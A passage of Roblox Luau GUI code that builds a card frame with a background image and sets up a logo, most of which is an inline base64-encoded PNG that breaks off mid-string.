----------------------------------------------------------------------

local card = make("Frame", { Name = "Card", AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.5, 0), Size = UDim2.new(0, CARD_W, 0, 400), BackgroundColor3 = L.card, BackgroundTransparency = 0.02, ClipsDescendants = true, Parent = screenGui })
surface(card, R_CARD, L.bg2, L.card, L.cardStroke, 0.1)
local uiScale = scaleOf(card, 1)

-- background image (asset 114358825458473). ZIndex 1 = behind content (header/body are 2+).
-- ImageTransparency 0.10 = 90% visible, card gradient still shows through so text stays readable.
local cardBg = make("ImageLabel", {
	Name = "Background",
	Size = UDim2.fromScale(1, 1),
	Position = UDim2.fromScale(0, 0),
	BackgroundTransparency = 1,
	Image = "rbxassetid://114358825458473",
	ImageTransparency = 0.10,
	ScaleType = Enum.ScaleType.Crop,
	ResampleMode = Enum.ResamplerMode.Default,
	ZIndex = 1,
	Parent = card,
})

-- logo image (shared by the open and closed GUI)
local MINI = { dark = Color3.fromRGB(8, 8, 8), edge = Color3.fromRGB(150, 28, 38), logo = "", locked = false }
do
	local LOGO_ID = "" -- optional: put an uploaded Roblox image id (numbers only) here
	local LOGO_B64 = "iVBORw0KGgoAAAANSUhEUgAAAhAAAACwCAMAAABpXad8AAADAFBMVEWnGSbfESMhHB6UCQzlmJ9iKSLoTDtLIh1kXBKYExGuYlztFGvKWlX7Z450TTy1X1ihaYSmgX2fq67XGR/laGjPbGn/nZ3gwL7h4N4+FBA8GhU1LkMAAP8AfwAAf38A/wAA//90EQpVAFVqSkBccHiPBweqAFWNL0CGV07FPzz4GEH/AP/BTGz/1NQAAAAJAQEuAQFOAQFuAQKOAgL5+PmuAwPOBANLR03s5+wrJytrZ27uBQSMh5AWFRfMx9Csp7E2NThWVFnX1NrzJynyFhRSAQH1Njb4R0x2c3nRFRRbWGQ0AAErFxd6d4QsAgO6t8P5Z2yal6QwAwO2tLqmm6iWk5otAgIvAQEtAQItAQGvFRTr2+WGe4j3h435Vld3AQLGvMY7OkNKNjj1x872p61mXGdsVljb2eJNKCoWAAHRJij4dXcYAAH11toWAAFFPUT3lpiLaGtsSEtKBAZLAgMRAQEVAAFPFhZvFhWth432tbmMdXj6WmcXAQFsNjeQSEr3mqf3OUUmHSP/AACPFRXQNTUcHCKslZrOqK9tKCmvZ2vzGySNVlexJyj4eIf2ucXOiIzLtbmQJyiwdXfRR0r1IxqMNjeuR0qvVVfOlZiwNzbPVlfNaGtLAwRJAwRJAwT6QztLBAWte4TOdXaQAwh0bIKNXGKVi6OwAAQeISQoIR09Qka8wsvSHSLMm6T5aoltBATSIRxcYWlxFhXa4ulnCAlQHCJqPEFwQjucoq1FQT3MeYL8SmdpHiGNPUOzHCKsIh2wWmPSXGX6Kkh7goz6qsROIB3RO0L6Ylv5iKdVFRJsIRzRAACSHCKRIBxuCAllBwlnAwSLFxW1rMI2FxhUTWRlYF2JRTqyGhqoPEH6yeP///9OFhJlBQitJiYRFxKxYV3VYlz/f3/8gnw+QD6wQjiqVlT/AFX5KytRFxJHFhZ3EBBsEROPYF2sjKT9DCfvMxn/Ozv7NWX/VVUeIB4LKSktJAlOJydRKiRVVVV2ADFyExNvGA9vFhBxJA12JycZoCOuAAABAHRSTlMYBwpn/RT9pRbPGw5u/epZ/fz9/AyuCP38f5v9AQICAQHKA7b9kAP9kqj8AfwMAPz7+/v8/Pv7/Pz8/Pz8/Pz8/Pz8/PwJ/Pz8+/wM/PxO/Pz8L/z8/G7Pjq77/Pz8/Af8/Pz8/Pz8/PzQ/PyQ/K/8/Pz8K88vT/z8/Pz8/HD8/Pz8/AH8/Pz8/Pz8/Pz8/Pz8/Pz8/Pz8/Pz8/Pz8kK9Q/HH8/A78/PwG/Pz8/Pv8/NP8/A38Lfv8/Pz8/Pz8/Pz8/Pz8/fz6/Pz8D/cG+/xLabEP/RH9/PwL/PwBM5YMEvz7Avz8+ggDB1TOV4z9/fz7BPwD/AkKBloDBS59rBEGTceMmgAAk9dJREFUeNrt/QVgY9mSJYrW7e6ZefNm5jF9Zv7fhyQd6QiOyAJbsiVLMsiWDJI5zc40pinNaUrmLGa6BZeZqZkZhxn+e+//xytiH9nOrOSq6ql6Xequuvdm2tLR3rFjR6xYseKpqid+/bS66rPXp+x15qE/8dSTv/kf/qOqz0ziU/aqnfjYDKK66v/3N6r+/58t8afrNdFS+zEaRN+pz1b4U/WqrmpUGj4ug/h3qv6drqY/+WyRP12vFqXu4zOIf/ffU5s/7VFEbe1fLYO4/dAte+rJ49X/z/9J1U5+2p1oc+NfKYOYVFuq2j8ug/jP/u+Ko+m//pRfqnVyy18hJ3FS0Zo+rivjTNW/++83OdS6T/ul0aT8lbGI6qpTH6tB/P2/3aI5Wj7tmeewojT/lTGI04q9qfbj8xB/+x+rYbXuU75KJxRVqv6rYhDNql3+uAzi7//0b/2nP1PCWsu/+nSv0mlZk09/FIvd0PDJ/7Itah5ARPXHYhA//Ud/uzithB3KxEPC1k/4qxEGMfzh09eqk5+CUORMk2pX6j4Wg2ivmrj1/0ipSjikfsrztmZZU/rPfGh7qFM+BetQ3aTFPyaDqK56VhlIacqbUW2y/VOO3cEgPvThPqVMfgq+a62svQnD/Xg8xC3VUbSr8aJdmfi38NU+svv6pIwro+nD+odGVT39KTCIBlkbeBhU+aQxxN//Nc1RdNjj83bl6b/8IKLxI8sUmxXlQxtE1Qn1odncJ8UgQjCI9o/DIH76ec2RcjjiKYfybFXtX/pdeOKjeivYgyq3fLhQrVlxKB/WQbRXV1d//LCsAoO4/WCWzFNPGlOq9vCg2xHZcyCqrP1LzwweYf2rGx4JhVDistz8Ye1B63/lw23VX1bxWwtpk7UfPQ7RXtv+TzVHuOB2RxFH/OV7CFk59QjHoeVRYkFFG5DkxsNg4PEXubpFccTlD1Hkq2YPfvLUs7eaJz5mg7il2CMfi0FUVf0T1e4IL7ndxZBdvf3rD3V41dW1+In2jwxcfPgGtFe1PDwyqG3SlNC0JFd8SV1L48nHDCermxTHJbX5QzmHk41IdTS1qe7hngILWUtLWd3e/kQGkY9oD6HIPIpBVN9lU//Je3/43+cd7kgpFE657ZryK3ddhg9GvGEbH84y6pAXNDxCYe+hBlHdomn2iCw3VR/dRcrk6ZOP4cUbmlQH1vhDOIf/sq4Fh8uhTdZV/SWwIfJRTW14YFT5iB7iDKC4k6dOnT7d2NzcMvl5FRdGeNCZKkbdDrs6efvW03UNDbXVtR/8pJP0a6dO1eHVcAe4+8T35gtNqtrf/gjpQ9ND7UG1q9FV+Xhxq1FWNaWlsfbRbdMezitPzhM6+SyCc7fb/giwFhay7nQj/u90I69l7SMfqzPW16mehEHYH1KgfgSDqK473dI0qSjTW3hNT0+vanZ8h9BeyVYqhNywCLg7VVEUuampqaWlpbmx4voamptkRVVVjX6AX8rk5G38fUPth7oItYemBe0UUA8/zB4UuzqwLCl3uJs6WYWJyy2nqvlt7ndTVMJJu/2dsKbUPkHiDZ//3zz9a5rdHQo71OYHL8ipRt4A9fgLy90yfAJr+fBwtrHOSgQUNohnP5xBnDqBTdXs9vzulSt/7/rfu563kzmEI6mSzWYrDUbCZBJ2GIV44UkP78LahrrmFnwNGJDDHaefcjjwbw3W09RcV/ukqVNelW897Ei+0K+pJx6SuiI50KKKpLSc4cvZ+vMJWdHcDtzop2vv48camuvYAMjD2Aewwo1PFjucmoQ5RKJxjdzDfVcDAYYsK9a50g7XUCw2TqHc1NzwwgM97rOCR0lLR0CieuvJYgj+gFPNTbAGdgB00YVDkWgxlRoslPeHbOI1NDs6OJgqFqORcBzLiJ2+Kyw7SRZFb/JOpFgMwXzoRT85iQjuzGPfHZ/r18KK8uzDfuu04qDU9P7xDF3+dvtyHA6CsdyGlmrr8DfgADjcZLbN5Do+4JkbFYRl2L86VIrUeMquTT5J2l7VcBt3RSi17KAo774O5lSLWDx7PB4KLUdp9few3CG4ZT5n9JiwicaGo3zlrs9pb1YFaIasU9XiRUQr/+pBDu0BHuJk86Q43t/ejQ+cDYfDA/REy5FQ+GwoOrhEJuFcmg/hL+JxOxmNLA2futuq6KMn6lrY3a1GUmW6ZdjHkE0ojxvVU4ZhH1CUWw+72xWHXcIiNdy6L5KhOlQlskxnTCR7k4f72jCpKvZQHCdQaan7g4p/t5weQkC1idYZZXO7Eh/Mq8rjk8bw87dU+9nl0aWwXQXSez/3UDcsvDP7AnphO/IDkeLoaHlpMIQvAG+miaVvaZy4Z2TW0KIqJw6L33YAiZry7K9+4fENolpsYn4gWow+MyAMEa5LloWNuMPRUafNNrrMMYTluu6dNlULN0t2rtlDpdYCMlXhcIRN1J15rCISVgQcp/aH2IMWVqmE+bR6z3SkvVnRsJyhlCqpiohHaie128e8By7biKYig2pqnviDw9DhJIIiUEwaq/4BuQdNceytqU+QcrZXNXzejigslArZtc9P3M8eTg7TfouFx4sWy4of7A772mAhtabKkiThh/gahk184e54vQG1XLW/uhJTIgJGWqgok79COMBjGcQpXBVqHk7+4i/xpx5/4QkoipiftZWLZxEhs0E8O/GQuKoWJoFQIgQ3mcK5wNvICr4YmUTDY2ScdtVxVlNu/18f/FNqPM83wR9p94JR65rwyZp6dikuIYOd4AVsb9K05mMWYVcjqTxfl8pkc+PTDXV1jbAG2iGl5YWngRvYFdmRiuJwPkGd7VkNp8iuOc7aKQkUDzhR/QEnprDXtexB1Xj32UZUwO2yko8Wn8krvCWWTSi3n204tg11LTL9ZOUBG2FIoUFchnb1n1RQjUc0iAZ4B20gGr0+TS7BeuGh2BropZGLQNoZibrd/HyTT//uA5sc2sU3tOOm0BzLS4WzWE/+IuQl5ObaR0OBJmQVEV9IU//xxAOBbYLsQRU7Uztp/2D4iVOjUmAW3o+qEoLHP65QBRyVJhb+IE3ZHVyj02h5R+t7U0DcROssKe7Rsl1RH78OUtuofP7X/gh+FvmFdlgZbL7rdsNm0hJR0lY30Q4TUp6eeLqxuYWskq0Ee6EORCNxPrDC49KjNuE36NXcQkaE56yEvH88idAoMgqX7lBbnm1EfvK37nXJPHXPs6zFI8+srdKlxZZQ8Qz4n/QhdLZDy+Fia9QdLbiRpCmcW9Q+BO5GuItHUimKL9nKUYdweBp5iUczCXLlCizR8UtfbGm/n6OtJmMGVtRMrBXVMXlXKYfMAe4BZvWTJbei2AVsXUuIQlibrDjXqqfxU5J9tABz16ysGm/rcOD703/hLxEqhRVVfvrxI4hnn8az/5riCNntk6+0W7vyefWOn7mNZR8+vITrVHcldv3diVtNslLx2ihfRqOcuVGmJ4ziMODApXZYp6k+80/x/O7oLIf0jAPA9Z16FA+B6zEeiQ5oypEtyHfcFg7Yw/xe2B2axYWxVI7Y4czInJtOnHrwtr6HpXTb8cP26F5qtlx0CH+nxuP47cbqh98X+BKXHMspd35auX0fcOt0P7Yrel4BNlBb1Wx33BGy1VLQTt7V7o6+/fshDWSppveES5hUNVxkt49ZBC4Fx97+slustD2ODAlHQWV/LalY1ug83R//8MkYyr8ChNOhff4LZK8Ajqpb7Nqpo+9T29LUfLiY1WQPbuXZ9kMP/JuAs1SxeJLiKA5GQ8CD3NE4rmQHZ6SUl5A5KLJwemfaEU4h8jtbaC1a0JEVqt6+O/B76u4nBdhyNpJnz9BPuMcEYPOJukZKf3j33KEBzb0377C7UcugoGAwxV6L3Yfc0nz61KmTBE+ePAWvhP8HSon/WfVz/2NDwy38DHwuzDpcRExVGE3F+T3l1UtIxpseHF1WN9M1OhByv710NgyLuDXxnlVdOhZDNTZRNXvtuswl2GqUnZB1t7eLnzhFISGvliP09v9zD3VakKVusb2Q79FCuL6aD6+np2U7LCK69PbefHQZqVUIAJS40PHAlISE4GE0eeIRoP4Plrqr2ift4UuaytaKbHGiRXWrxwyirvH4Tfm06gCZ+fAPJn71//J5lexB3OGq3b389Z8sLY06neVCMRoKRyKXLuEywsNWwrM///OqvzZppyx3yDY7Ty7CjmwhQlE9Nrq54UEeoll1XCJzkJvr7vi5V3g74TFVx3IU9oDLNTxK2brmiAymInayCb5o5Xu9lMkmvvuUgbiMb6LYU1HEEvloKrUmTCIPuE5uOnVfTPvkaTqc2Aj38v5QKuymYBQe6U7Ao4WSNFm6GIW/IgdRp4Uvqcwyrm0A1kf5Eec37vmffG9v381n5FfFpY5vZk+FVAaZqsU24GQoinu+db/09tdDWLujq9MeDk8r8XIIbzh8DyM+/bAoGcDmpOaGQ5p8j431DMrScAH3pkPXwpnYL6EjigHoPznVPEkHj2xTU0SKgYP/r3+yDwygvBwKvelwrDKOibBiEkfMss3/7mfIA9wEJjpn50MELBZTxUgkEooz4HLyvgbRorlxWOWWOxwJVdiIjapS9KBGnLOI88n70w2Lh4NJFIvFyG7FiVWuF2EKssifBc4WjqjihKUiiMpg3flnipFpjori5CVaGhvuaQ0E1sGaHcVItAx8FOBHPM/59+1biLnqUGMBgsYBsCTdKMJ0TlAcO2lfjgA1qG4nsE8WtgpzCJVtpX0bwm0YtTr5hYbTTbyC7v1BB0LJ5soWvzBJAb27YGstLDNsIjZCscMcZeXN2aKCFKXxHvnZQ8gaCBomkADGERvfEtDGbXyzkNb0i/dO2uHrw/hboJH/a0KGaKvPI7lQ2UlgURFURfcACs0uA/Wz086woaiTz74gfP4f/Cf//n/6Z8Vi6i9mWxlLdJbKhRQ8Cdx7OAzPR1HgiZP3NIjaFjvS1ArudQfuXkvHD8+S35udJ3eEzXSk3JwKkWdQV3cvRsQ2HVUu2AzAqhpY+73z/IeaCIZk2FJYtcxGHXgmskp/PP0v/yXFEk3NjXTpNHAt7cSJ4f4m3kuFgNJnUqky0A9bOVXEYcCHqWKXRbgDGwUQPZjCYZe/wCvpWIpS1g3fJvJ5lB7CzwwujeI42fbc5OXo3FPKoCrqcoTIHbi6GiqemsIyR4hO1VKUQzEgapeikTwsIbQ3yBjGXbn2K0jX5XtC5g3Vhyf+F59FBAj+oare/sLEr95C9IJz4bh3eYvgReSKDvXnqybgG2iv1YvFNXYPdCnAP5zdcwrQmOzWrqlWMijqAyiCIV/+/G48Hg5HnhkkiyjtLZ9lLNFu7RRFSEe9KXcYRJPdoTY1fhDDh/9t4uPlCKUGw6o496DQuXlB6WaVeFsqEXklFpU5bSaINoT1PHQgsmN+kHKMyo+tRkJsWav/8pkB9e5LR7wb8Ae6pCgsctqWlgUaJlf8EBsWpVjSVvl5WaLiACBo1R6N0q6TocCzwk+Gz0bnoxF3aGlp6Pe/hwdS6f9hVUAm1VDKYQ9F7JQwiUu19h/cprwitO+0tZZ+f2l+eRkYSiTEQfFy0a3iI6W7QKm6fhyapuq7KQxwCbcaD7PvhtuwB3cBH8cfRv/YQ6v35q2A3A6XNhhCrHOLg1npZzfL34UpqnTvIiILRedT88AO58vlwlK5EA05rHWhTNRKjuhYEgTkdkdmnSg/UVTp0Ky/FQeKVqHl5F0G0Q57EIZS+4Fr7OlJmcAPFDPy4qhRrO6IWvsi3w1dSdLUVN/WwpVU6vlUqjiI9IozHc1yZloIsKukVvaTHj4ft5O9TK89g4D2mDmId6OTjOeHJwErZ3b/7Nmz7kvhPJt35fs47BRTz+2jWgVs4QXkDZ/X3IifinQDYgcoUbTHqS4E8zzrXvrBvyBjxobjGrTjPwfKMEp7qJinFZSb+UCDSw2vWiwOtf7rr1NkOSCsGiF/3IEnw7e5I6RsoKKNJN+JRLN1NEvKH32himNbQLYESQ3+foRdDi2KxlZbd0+M91nY5GDBTscYZ0bZGi3fmOZPJg8Nj4mcwUElDfdZSifdZ0MRVBvZEYs4XyM3YOfsA5FksTTqTEXDFXAZkAUwC4LchvvJ/9fdYRBo/EOB8OQ962515JxwzK5fVA5zUIK9OOnlixs/kEi4Fha+dPnKSzuLYzMzF2Y2zXTmjXrTKSpg22vYE4J7ZCAJS7v4BeUOM0I4QfClpHw78kxxLa8egR/YNLtMLvJSHr4lWngmxWlTnqoruAOplKLRMdfcFw9mpzUYrvwsQOvPg/viULRIiAJQxh44nKFDj/Uplf6FqNvL6vWULIfPRor4EGQlkUsEq9DNVTdxG5tF1bh5Z5kPFR8nnDWsMJ1QTer/XGW1QPpplPjA3brLGtrrmvHBU+rk/1hV9YsTt7hSFZoPLb/NOxkP0xtLqtZ85h4RZS1+HLtYwM+QH1tLlTawSDK7Uy2SeiZktyocsHKHcHUyQVThONmBKDLY84gS8LzIqNT9cnQ/HBZlpNt1Dcc+sfok5WCNxwyinZQSTt4P+uOd3C1sIwHH1bO1sDC+c/XPgKYXb9x4fvD5568dXJuZmZmbm+vRu1wu77F9XtdfTNcHe99/35edSe3iixCOAeABBiC2XD4WgQqnKCm7zzwTiUQjA2trkUsc8kgUHTjC+O3w3lI45BBHgCIDbZU8FC2IuzhaOMAmSZokf6EaKUK8GKfPC5OvjP8oeokCDqtU5AjRvYPDpcrnC6NTsjvsCIUUfgzUA3dlcQXT8u7CC7rDqdazwnzYEykX6VzAEUktZyzosUmepHMrf1tu+c07wooJKhfLfCfdevb2JBcjcJM5kL0s7UVxfVFcjkVtar+nQhjKk/gZOtIIOga3r30TflSp2MMAZ/siXLegpsptYUfIELoUQnEUdWhyxxKF8BcLKSCVYSR0qGZ87oNMpTqKFp46CijvExy/0MzmoKUKv6duXRwsjL51bSbbZgQWIoPh1W+OfSUd0AOvv3pkBV6vq69PxytgGEYsmTR9Hn1EN/RX/TMH5wlIgbUipKRtVIT3U475CSsyUFfXLl4spiJxOzsj/JTmxj9YmmiRj7x83IUA00jNzh6U9ctTuInkz//RJA5WYYAC8sggoUnxXbGZhLLCD4SWkLvCHsKRwizuGDvujKi9EvTYI1jBSgEB6APFQPtlvngZlb08epMCeRnf41eqqifqTlNJkjImWYkq4sIQ0MifNNyapOSIzFljyJNDONxYdqQGKeceBVby1M40WPz3SjnrCOoPx+nIu8ODszM7sSmHWC24qfkQ7zIvRFPT5O3PT05OWiWGCqy8GooMjobs4vTgn8VIFH/iJvxDnfyH90N6Dw1i4j7Jc20LfV0lPlq+eGMU3IcfF2eea8vOeIx/9md/UdifHev080v36wF/IODvGg/4/S4X/T+swJOu9/U66z2emOExDdfIzFU8mF2T4nF2BdgiVDcoolHvyFaP/juHHBpFlgC9saoAmyMpdyVwYj4W3sWdwsXkHFpwjVO4RZXBSAqnGLuEFdUsRI+gO77rHG6U8ZdSoRCS5cE84Eps2dk8+VdcIGyNDgIJGKBHOEeXUdlWoLvDrkxfHyxcVPANJPmdValluIkdm0ZgGxKc85Lym2LV/rcnG+EPZOWXcYwBeSqOsECVHXTaCf93FM86yNss/sUCTKvl3hV6+AU7TpDbXShvLox5pMsUP9BXCC+HNAuZQqb+67/7uX/4x3/81FNPfeFX8aGUn1slLxjUpThfjPhfl3vk5zWEzkBkGZCrvndd+qmHNTU3UaC0Oziaunh9a4p3K9H35auF/eyOI7x7dZNChF7TYwQ6Xbgs6PUqbAEGQh4ime7w9bb6zGQNrCRpegKSTk4CK/GMankELY9s75lo2F7JSe98kevWJP2yBAwjSrA31odQQ4fFGKLtiAwiC2+1laLquFgvrAOKW0oe+Qa2w6GIkpwwISod0wVTRuoQjaTieZxfvCdsjv2V9VhKPhwJrUWfCVMuhOjt7XIULiJ+Ec961iHbHRUsjRMr7DucmKzuXZQlQtT/y5N1Fl6QTxWBbTkYCztLaJCI+OiywzdA8HB+dNCOpKj/g5vzCgrXmszPBkDJdq7P3JD0EYlDcWWtaLfy/eYv/GeV3/j7/9Wf/Nw/+u//D5w7SJLlFmSV+Eiw38T2f+7Xs/IAGqsclEvdl8T51MNaH3FSdlOp63ejTlNXkeg8/01t10OH05cx08k2j0GXRIz/nfR40mZ9vY/+trUjndRxp3jb2tY7N67DR0RKA7L07alKfaZYXvox6naC6nGUjhJ6ICNMNLaxLOH4M3YLqqUFdotAYnrt5s3n3nijw+ac+aX4pWlRCo5Tzf/G81O017SgFGAJ69LEjX02ukTA3uzQAPZHtcp20rQsCyhdEu4rEmEDpBtpuVTa28MNXEyFkV9wDUbmIF4TVx58l33UpHvjb4CDLKxP2S0UBpCS4GfscGH7b++9vczmIAuSHjZ60LmNUFaVPlgga2iSOVwnLxEvO4NO30bCtW3ZQziiVRLLf/LfTjQQ1gDyc8ukIlJ+QjHtDF3b184zFUm7crCZzXmcMwr14iLDhv3LjY9nEO1czQYfRVYjF79h+XILABKnTV7YK30NT+DKBQUA5uz1+ToyeMEOfL5gq9OJP2PQJAhzqdFdkuRyScbmt2QpPzRrlxKjO9bjY9FDA0Vg66FImIu4MkP0uLIHovmE5wJMyKEoYXEsEFGw85fVte2xCzuuRE263mkzR1xkYfRmeLsBBLwE3ip8RZBrFtEktmz1Im6KAj9bqgjfr6giclEuXISh5q2SjSLSEmYkYU3ngei0/qRQSMVhDKpm3We0DhS3wp843IO2K3BJh4Hd1I1y4SallJTuugndss3TF2L43E7HNlzYdxr4NHxK9T3CB5XwFHgJe6q0uePM+HV5LCER7q+Cq2hXju5XC2sQHyxPX1nTJAJdNPJ2W6OzS7OjG5nMuy5J77XNXLFHd/EOEbaIusf0EMixTyEl1/LyMZd7GPuRqdqnXtpeof9d02uZRDDoy2RM0xQ20dHR4fPBLpxBn49uFT8uFMmbm40rCHgvKVJf6eYiv7dImxlUsEIDjQtykcGofcE0vNhULA8fTEIsyfinF8YuGDr+wJWDOeDWqvG4Ejrv5fUbFzrM67SevLOOcDRCdwwlK5dvbu9c2bW/WSgP2ZzfBby6S58Mu0mMzR4gTtTmC5H4dD4OAIp3j9HNSHFWfLs9WKvK9lA5FVO/DFgUzBEHEG5nZHeXDUTeunJ1Zsh3EWgQKsMUsxSXCkuthdTXKUcWrFK7480SDs3IFof/d4Vv1QxoINbCOufLpZkv+TKSy7vwZQ4oVU7fhQWoFqXd2pzpK98dHcUXt9slCrnIpuTLgxtvvF+fzhg5fIWOzWg42kU+eRC0s3v7iPsZxMTtp6ubsUUqH7Tjt7vlz8kTSlLXQQBXwUpnlq6G3o60J2nU0CsQwD9GzGP6yDDMLIzEE6sZ8fr9UiJYxqpecoRl6XmzZ6wnwSgj84D4X1TUp7T7/M3SaNx+UNrycqYl2xVBnsCKrF58flt/FU+R6J5pFQB9r5mEcYxfHZu5edXw6OoUnyb8yx7dL1DaoJxfHNsZh5dKLMyw3/K9NCKfv8m3w+Wx53w9WEiHCj8VSUXy33Yw0IW45vdShWKxRJ/hnAej5VvsTsQGKFdG8euOcArA0ZptyHlTubi9eHX72rULixc2YzigKl3eqhvoKLgCe2732TghYw6yifB8a2/GN/bcAj3mXTtzqp/dJtAXSb0+lB0zbT4E6VLPByMsSVQU6XgsXH1+dHQ7dRUOjA6ONjD6DOAZ/P0PL0v+DU8608pxN+C37QWNwplL8D/N//UjGkR11cnPq89OapwcihhV6j9x4jReKC5YRoHdoRDsgscvxfTO3+BQAo6gJqCLtCNQg3gilsvU+9IvJmMGggqPobtqzBXdBF2BOKzS9EyNt2vncteUTKFT5YVN37p4o1hc2i9dc9r6VPFxqj2P2EAlh7d3sEOOqa8nZ/paWy0k39ahdxnGXNIY98wk5GlJJAy4i6IpIN1rqdTVBf4e3Vlxw9mc9QbQ8vzVCwczgVhM7wMFio4kZzYUvAAqu7L9O4tTSt9/wAWU0ncv7mpX2BLowxcP9g9gD/nQfAE08KWli6XWn2y/tOHzeTr13KaLQhNcSAA/AVIT8hF1iMqLRvlrqtV5cM6py1tbdGUpx7uNG1okDgopO9JuON/H47bquiHpbBByQhbhoqh3rq5ev3HzoLy0Pd7VfW1RpajMTvmzPQySBEAO2iFXj+R9Df/haSUvl7J/d5AB/Wky+aaJRzOIMygUTk7ykWS/29J4jA51prZxWGQ8CHjgPwZN77qpd/tojX1mNka+QdeP4Cmv4eNo0zAQdep+z4r0lVkV9o+EQLn6etolyTsHB9uLa4gf0LRy6eKPB1M3rlxGIH6xHDSxaC7aAHipMIBHrMPOtbeQTHSNz51DQmsFKbiThiiE6Xj3K/Vv5OYS0o6VnjkodgsNDc0WzmP9phZy54ZEVIPfCDpbx65ujxu6/q6nzdsji6U8xEL6blyYe52uJM/7wuScvrcU+ZfO/6yv6/oivsxGrgsHUIvk7ShrXHluisqweByfme7NZL3KKlUiiQo0CBkugsipgCRTiIt8at7pbJ21GZJ/J4E7kJxEhTHWcELiHVep+PftWaevA2+aNXKm5OEQXL05O1saOjcz89ZsyTc0NNTa6sskkcIFkoZLvj5FRk3XavEZypsomiWLGJcSiS79Zb7XnbM3tChBhBSv4qjXPZpBgL9DLpoyc6n/g41tZxoaha8i96TMpF1msMa0dsZj5PgqX3GN6Au/06N3tyWzL3uQhOIK8eBG8bRJ3bbrWBn6ocszHVkKNle6s/vlUqnkHCrtH1wBkzMRwOm3OXPd8JQisAB6A/u86TO7ZFfO2epDXOKr7zDNet9vmPUvp7MdOJr+gMf0dCF+8nLaRZEoSnAl5w/+39/oMTs2O2AEsBskwrjF0rmNYOnakAmwBLcNrjJZq5gDHMfOxgZ9iy4jZ11J+MVW3+aYq+/CObPH5fUbujxNxCkAJNj3m159sc1n+apumPB5tgdJiy5T/Ke5rVoc3APO5rWlA1TMgobuyfYhCadLGWSkUycbTg1bEZXdTcBi+aWvkW9q7TCDhrThEkTKvu0/RTr//Xfxrzeczvqk0W14Mr6NLmmFkm4H24MjaueKoMIwoDSOT5nLdliP17qjDRwcbHGWjeN++uEGwSVXvLVC9ZT7kT2qm9kpK3Q7lzymLWb08ml1mlks7ooe6AaKnUB9Y3yj3iW5DC+QiRojl05nfboRLHDuhpUYcnq8rphpjHR1/d9u7qPOfOVLXToSV0+w42Wf03R5XZWrk1KMy6U3dK/us2VqDLqAamqwKjmjuxsH9kVPJuMxYvVOT580rtOzAVzA2twovT/0C0s4SYhj6uszafxeOu1pI9M02pJ+l25gtUfoUzTZCnABZ28mYaWwydZW4YGwJ/88m/WYczkP7Ndr5GJeeTEBe5DpXpD+bFxK1viNes6oxqelBHko8g+XBujCs7tFWqAQo1Ra9CXHz9GbZjw1+o7w8cyvliuhqoKqDYzs2hdfEu1QMOAu17mESKEQyS7C5GPiAJKT7LWlE9Ny3444NHRS8+5DkEDBI0oIy3Vn5WpFaenaW63wFKt06YAKUf0QgyAKH0IfNyFFzQ/g/qDWyziRrFwJ+pw+vd4ZHKID6MOKHS9nwBrwSLpLDwCpwqY4zaQJCIdQeUm6hjuGLpX33xcrP9TKKYPZ68TBDHo8khdb1bXICbh8wfZGZzJo83XiHvr/Evr1dwF/ER7m6sQt6+F4or5P6qR8XSzO9Y2v6D24zJxvvdhtBAIEqOt0oXUycNaW9eB4BZ2G1+iii1uU6Xav+TwuVxs8UH02a3YEyTXUA6uHqwv4XTUGPFcG3uNCghebwt3neyS9PtBmBuk8+BOy/HsJKn1J9mcI17BiLbYLTZk6yL1uvG/dQaa0sSXJ4YEKgUEE7+cjsIfVUZ9hWhsIGMLQz1nwiEIgE3ZY8nusdL/X9E8rX7xKn2QX8X6YkgELzSGfATdYw5F3/eZs5vvj53dvpEZnZwtctYFzOvlgg2hHQ4ebXBtTRSaqH0CKlwQQrZVtZlpPkxMPBluDXZJegZUFrSfRJfkNFxwEvDMufqdRX64YxEwu4HSR0bi62zY2Z0uUpB6ZshN7j0Bxc4puAPnAFkzjGumWvASOwwxG+iQdhRS4Iq/XHzBMAhfw0TMJwoywNvLz9a9LBoIyX7YbMIjLrxsxhAwj8FteMqKal5EXOxHDu2bYhChWuXzg7IVtOX0xmIzRBojD6YM1GIZe0x2De6GD6ayRXAc/lGQ+h+rCHL3pG2/QjdH7MgBbaauPQxgtGlesnaaoIApSZjw1VEIC6PSJ+zyYCMB4lcgz6jHgPg7YSY7Mbnabpu9wJTJJYRAEmODHnjPoh/WX2SR6DddXXZSsWaQ6lJPx/eXbt/myjauS1+M1spRXpfWFwjTAvOvfnCJ3OLWwS0mkIp16kEFUs75cmBpoYAu1tx+gS/o0l73dknTFZujJJODKep+JOJAM4qj2hC+7IJkmzlbMk8tg2Twuz+wUoQT4mbEOry3HoeeKS++em8GZNHO5tJlljBNLZrwem0swCHvNVo8j49MlF1VOXP4ABR/8qy5/DN63xoNb0tQRb5K/Roiijvo6101kE1lkQfh57Jtf+K5EtwEDQSTW0QqH45HgIGTm4awWzmV8MDoPvBzdcTDgetPodHnXyX4MT5aeKmh4XR44Lkp5lOvlcwHdVk9YCPCWegRLkmuRExElNGDhy7T4+QhqbfnUXnRgdxvfoQagPi2FZCCaVS6BPijz1lDVA7mdcv68XekcMY+ORv1QF60CcULIvPDd/Qhk0vWwLCf8aMBPH0SHABsXiSDhbDxDZQeO1bo9Uhuez5f0J56Pyl3bXz6OKJFjlE89yEOgwSeV0lTRktygPkjWsJmeES5CHfJIMcPEBZ31JDdcepcoYAqjgCsYz3XU17QByzZpQV0rnm2+svH3XUFXa0Z6zeXvpBDDwD5R0tqpd3voR3s9aYO+O73R87b6Gp+tw6C/hoegFZDW8Vs9Y/jQmm5Y24tpnHZjnXy5gyK1sjNt9mK/23T6eYN+wdvVRTXYGrgXBLn+Tnhdp5npnhPPqlwYSnfics66yMj8nbgFzCxiFLpkAjUcvNHJTkv+ni5Rp5XUq8/D82R4zzrMXFKv0clDETYQjxxRxDQBgxMQfin0ncXfec2L+yqbCdo8RpDtNxShNAQ5UTSiChOSdmd6Bf7bS0fDU7/BGFbkHXFt9Hi9ugQjz3a02nySN+sSBXm6KrQIGsqaiV97S2arPad7cQH3pv19C9OOqz3SEdHMOrXKMRroUx9QE1O0s0BamMGDcOKBvc0TjPMBnR39Cly7B2WMNqPG78eKaJIgOCi882MB3YPjZZKDdjr9K8EZoi3QL2+V9KDxml/vHIFB1NSM+OEoAjpqIUgygplgzTql0fTcV2HhPtwZMQoEkGZ5Jewx7bSrKzCX9cAnwU1g+5MGnV263Ms2Hzyq72WjG46hhn7AMAgjoXBjpq3GK/m7k224ZnJfmRNFlcXNdKeUtDl/47dgdF/VdXwf/KqfK3YruJI89b0cNieRO3sZ8qb15KiXwhTcLLHAazm/a4wuDNk+6FatNruBa